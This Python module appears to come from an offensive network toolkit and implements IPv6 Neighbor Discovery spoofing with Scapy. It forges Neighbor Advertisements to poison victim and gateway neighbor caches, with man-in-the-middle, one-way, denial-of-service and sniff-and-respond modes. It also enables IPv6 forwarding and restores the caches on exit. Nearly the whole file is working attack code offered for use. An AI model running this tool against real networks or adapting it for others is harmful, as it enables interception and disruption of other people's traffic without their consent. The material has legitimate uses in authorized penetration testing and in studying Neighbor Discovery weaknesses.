"""
IPv6 NDP (Neighbor Discovery Protocol) Spoofing — IPv6 ARP poisoning.

In IPv6, Neighbor Discovery Protocol (NDP) replaces ARP.
Hosts send Neighbor Solicitation (NS) messages to resolve IPv6→MAC.
We respond with fake Neighbor Advertisements (NA) claiming our MAC
for the target's IPv6 address, enabling IPv6 MitM.

Pair with icmpv6_ra.py for full IPv6 MitM:
  1. RA spoof   → attacker becomes default gateway
  2. NDP spoof  → attacker intercepts specific IPv6 neighbors
  3. IP forward → enable net.ipv6.conf.all.forwarding=1

RFC 4861 — Neighbor Discovery for IPv6
RFC 4862 — IPv6 Stateless Address Autoconfiguration
"""

from __future__ import annotations

import asyncio
import random
import time
from typing import TYPE_CHECKING, Optional

from rich.console import Console

if TYPE_CHECKING:
    from core.session import Session

console = Console()

# ICMPv6 Neighbor Advertisement flags
NA_ROUTER    = 0x80000000
NA_SOLICITED = 0x40000000
NA_OVERRIDE  = 0x20000000


class NDPSpoofer:
    """
    IPv6 NDP Neighbor Advertisement spoofer (IPv6 ARP poison).

    Sends forged ICMPv6 Neighbor Advertisement (NA) messages that map
    a target IPv6 address to the attacker's MAC address, poisoning
    the neighbor cache of victim hosts.

    Modes:
    - mitm      : poison victim ↔ gateway (bidirectional IPv6 intercept)
    - dos       : poison with a dead/random MAC (kills IPv6 connectivity)
    - oneway    : poison victim only (outbound capture)
    - responsive: sniff NS queries and reply with forged NAs
    """

    def __init__(self, session: "Session") -> None:
        self.session     = session
        self._stop_event = asyncio.Event()
        self._loop: Optional[asyncio.AbstractEventLoop] = None
        self._ns_queue: asyncio.Queue = asyncio.Queue()

        # IPv6 addresses
        self.target_ipv6:  str = ""
        self.gateway_ipv6: str = ""
        self.attacker_ipv6: str = ""
        self.attacker_mac:  str = ""
        self.mode: str = "mitm"

    # ── Public API ─────────────────────────────────────────────────────────

    async def start(self) -> None:
        s = self.session
        iface = s.iface

        if not self.attacker_ipv6:
            self.attacker_ipv6 = self._get_link_local(iface)
        if not self.attacker_mac:
            self.attacker_mac = self._get_mac(iface)

        if "ndp_spoof" not in s.attacks_run:
            s.attacks_run.append("ndp_spoof")

        console.print(f"\n  [bold cyan]NDP Spoofer[/bold cyan] (IPv6) — mode=[yellow]{self.mode}[/yellow]")
        console.print(f"  Target IPv6:  [white]{self.target_ipv6}[/white]")
        console.print(f"  Gateway IPv6: [white]{self.gateway_ipv6}[/white]")
        console.print(f"  Attacker:     [white]{self.attacker_ipv6}[/white] / {self.attacker_mac}\n")

        if self.mode == "mitm":
            await self._enable_ipv6_forwarding()

        try:
            if self.mode == "responsive":
                await self._run_responsive(iface)
            else:
                await asyncio.gather(
                    self._poison_loop(iface),
                    self._ns_sniffer(iface),
                )
        finally:
            await self._restore(iface)
            if self.mode == "mitm":
                await self._disable_ipv6_forwarding()

    async def stop(self) -> None:
        self._stop_event.set()

    # ── Poison Loop ────────────────────────────────────────────────────────

    async def _poison_loop(self, iface: str) -> None:
        """Send NDP NA poison packets periodically."""
        loop = asyncio.get_running_loop()
        count = 0

        while not self._stop_event.is_set():
            await loop.run_in_executor(None, self._send_poison_na, iface)
            count += 1
            self.session.stats.ndp_sent += 1 if self.mode != "mitm" else 2
            self.session.log_event(f"NDP NA #{count} → {self.target_ipv6}")

            jitter = self.session.timing_jitter
            delay  = 5.0 + (random.uniform(-jitter, jitter) if jitter > 0 else 0)
            delay  = max(1.0, delay)
            try:
                await asyncio.wait_for(
                    asyncio.shield(self._stop_event.wait()), timeout=delay
                )
            except asyncio.TimeoutError:
                pass

    # ── Responsive (NS sniffer) ────────────────────────────────────────────

    async def _run_responsive(self, iface: str) -> None:
        """Sniff NS and respond immediately with forged NA."""
        self._loop = asyncio.get_running_loop()
        try:
            from scapy.all import AsyncSniffer
            sniffer = AsyncSniffer(
                iface=iface,
                filter="icmp6",
                prn=self._ns_callback,
                store=False,
            )
            sniffer.start()
            console.print("  [green]✓ Watching for Neighbor Solicitations[/green]")

            while not self._stop_event.is_set():
                try:
                    pkt = await asyncio.wait_for(self._ns_queue.get(), timeout=0.5)
                    loop = asyncio.get_running_loop()
                    await loop.run_in_executor(None, self._respond_to_ns, pkt, iface)
                except asyncio.TimeoutError:
                    pass
        finally:
            try:
                sniffer.stop()
            except Exception:
                pass

    async def _ns_sniffer(self, iface: str) -> None:
        """Background NS sniffer for responsive poisoning in mitm mode."""
        self._loop = asyncio.get_running_loop()
        try:
            from scapy.all import AsyncSniffer
            sniffer = AsyncSniffer(
                iface=iface,
                filter="icmp6",
                prn=self._ns_callback,
                store=False,
            )
            sniffer.start()
            await self._stop_event.wait()
        finally:
            try:
                sniffer.stop()
            except Exception:
                pass

    def _ns_callback(self, pkt) -> None:
        if self._loop is None:
            return
        try:
            from scapy.all import ICMPv6ND_NS
            if pkt.haslayer(ICMPv6ND_NS):
                asyncio.run_coroutine_threadsafe(
                    self._ns_queue.put(pkt), self._loop
                )
        except Exception:
            pass

    def _respond_to_ns(self, pkt, iface: str) -> None:
        """Respond to a specific NS with a forged NA."""
        try:
            from scapy.all import Ether, ICMPv6ND_NA, ICMPv6ND_NS, ICMPv6NDOptDstLLAddr, IPv6, sendp
            ns = pkt[ICMPv6ND_NS]
            target_addr = ns.tgt
            requester   = pkt["IPv6"].src

            na = (
                Ether(dst=pkt["Ether"].src if pkt.haslayer("Ether") else "ff:ff:ff:ff:ff:ff",
                      src=self.attacker_mac)
                / IPv6(src=target_addr, dst=requester)
                / ICMPv6ND_NA(
                    tgt=target_addr,
                    R=0,
                    S=1,    # solicited
                    O=1,    # override existing entry
                )
                / ICMPv6NDOptDstLLAddr(lladdr=self.attacker_mac)
            )
            sendp(na, iface=iface, verbose=False)
            self.session.stats.ndp_sent += 1
        except Exception as e:
            console.print(f"  [dim]NDP NS-response error: {e}[/dim]")

    # ── Packet Building ────────────────────────────────────────────────────

    def _send_poison_na(self, iface: str) -> None:
        """Send forged Neighbor Advertisement packets."""
        try:
            from scapy.all import Ether, ICMPv6ND_NA, ICMPv6NDOptDstLLAddr, IPv6, sendp

            dead_mac = "de:ad:be:ef:00:00"
            src_mac  = dead_mac if self.mode == "dos" else self.attacker_mac

            if self.mode in ("mitm", "oneway") and self.target_ipv6 and self.gateway_ipv6:
                # Tell target: "gateway is at our MAC"
                na_to_target = (
                    Ether(dst="ff:ff:ff:ff:ff:ff", src=src_mac)
                    / IPv6(src=self.gateway_ipv6, dst=self.target_ipv6)
                    / ICMPv6ND_NA(tgt=self.gateway_ipv6, R=1, S=0, O=1)
                    / ICMPv6NDOptDstLLAddr(lladdr=src_mac)
                )
                sendp(na_to_target, iface=iface, verbose=False)

            if self.mode == "mitm" and self.gateway_ipv6 and self.target_ipv6:
                # Tell gateway: "target is at our MAC"
                na_to_gw = (
                    Ether(dst="ff:ff:ff:ff:ff:ff", src=src_mac)
                    / IPv6(src=self.target_ipv6, dst=self.gateway_ipv6)
                    / ICMPv6ND_NA(tgt=self.target_ipv6, R=0, S=0, O=1)
                    / ICMPv6NDOptDstLLAddr(lladdr=src_mac)
                )
                sendp(na_to_gw, iface=iface, verbose=False)

            if self.mode == "dos" and self.target_ipv6:
                na = (
                    Ether(dst="ff:ff:ff:ff:ff:ff", src=dead_mac)
                    / IPv6(src=self.gateway_ipv6 or "fe80::1", dst=self.target_ipv6)
                    / ICMPv6ND_NA(tgt=self.gateway_ipv6 or "fe80::1", R=1, S=0, O=1)
                    / ICMPv6NDOptDstLLAddr(lladdr=dead_mac)
                )
                sendp(na, iface=iface, verbose=False)

        except Exception as e:
            console.print(f"  [dim]NDP poison error: {e}[/dim]")

    # ── Restore ────────────────────────────────────────────────────────────

    async def _restore(self, iface: str) -> None:
        """Send genuine NAs to restore neighbor caches."""
        console.print("  [*] Restoring NDP neighbor caches...")
        loop = asyncio.get_running_loop()
        await loop.run_in_executor(None, self._send_restore_na, iface)
        console.print("  [green]✓ NDP tables restored[/green]")

    def _send_restore_na(self, iface: str) -> None:
        try:
            from scapy.all import Ether, ICMPv6ND_NA, ICMPv6NDOptDstLLAddr, IPv6, sendp
            target_mac_v6 = self._resolve_mac_v6(iface, self.target_ipv6)
            gw_mac_v6     = self._resolve_mac_v6(iface, self.gateway_ipv6)

            for _ in range(3):
                # Restore everyone's cache entry for the target's IPv6.
                if target_mac_v6 and self.target_ipv6:
                    na_target = (
                        Ether(dst="ff:ff:ff:ff:ff:ff", src=target_mac_v6)
                        / IPv6(src=self.target_ipv6, dst="ff02::1")
                        / ICMPv6ND_NA(tgt=self.target_ipv6, R=0, S=0, O=1)
                        / ICMPv6NDOptDstLLAddr(lladdr=target_mac_v6)
                    )
                    sendp(na_target, iface=iface, verbose=False)

                # Restore the victim's cache entry for the gateway's IPv6 —
                # without this the target keeps pointing the gateway at us.
                if gw_mac_v6 and self.gateway_ipv6:
                    na_gw = (
                        Ether(dst="ff:ff:ff:ff:ff:ff", src=gw_mac_v6)
                        / IPv6(src=self.gateway_ipv6, dst="ff02::1")
                        / ICMPv6ND_NA(tgt=self.gateway_ipv6, R=1, S=0, O=1)
                        / ICMPv6NDOptDstLLAddr(lladdr=gw_mac_v6)
                    )
                    sendp(na_gw, iface=iface, verbose=False)
                time.sleep(0.1)
        except Exception:
            pass

    # ── IP Forwarding ──────────────────────────────────────────────────────

    async def _enable_ipv6_forwarding(self) -> None:
        try:
            proc = await asyncio.create_subprocess_shell(
                "sysctl -w net.ipv6.conf.all.forwarding=1",
                stdout=asyncio.subprocess.DEVNULL,
                stderr=asyncio.subprocess.DEVNULL,
            )
            await proc.wait()
            console.print("  [green]✓ IPv6 forwarding enabled[/green]")
        except Exception:
            pass

    async def _disable_ipv6_forwarding(self) -> None:
        try:
            proc = await asyncio.create_subprocess_shell(
                "sysctl -w net.ipv6.conf.all.forwarding=0",
                stdout=asyncio.subprocess.DEVNULL,
                stderr=asyncio.subprocess.DEVNULL,
            )
            await proc.wait()
        except Exception:
            pass

    # ── Helpers ────────────────────────────────────────────────────────────

    @staticmethod
    def _get_link_local(iface: str) -> str:
        try:
            import socket
            for info in socket.getaddrinfo(socket.gethostname(), None, socket.AF_INET6):
                ip = info[4][0]
                if ip.startswith("fe80"):
                    return ip
        except Exception:
            pass
        return "fe80::1"

    @staticmethod
    def _get_mac(iface: str) -> str:
        try:
            from scapy.all import get_if_hwaddr
            return get_if_hwaddr(iface)
        except Exception:
            return "aa:bb:cc:dd:ee:ff"

    @staticmethod
    def _resolve_mac_v6(iface: str, ipv6: str) -> Optional[str]:
        """Resolve IPv6 → MAC via NDP solicitation."""
        try:
            from scapy.all import Ether, ICMPv6ND_NS, IPv6, srp
            ans, _ = srp(
                Ether(dst="ff:ff:ff:ff:ff:ff")
                / IPv6(dst=ipv6)
                / ICMPv6ND_NS(tgt=ipv6),
                iface=iface,
                timeout=3,
                verbose=False,
            )
            if ans:
                return ans[0][1]["Ether"].src
        except Exception:
            pass
        return None
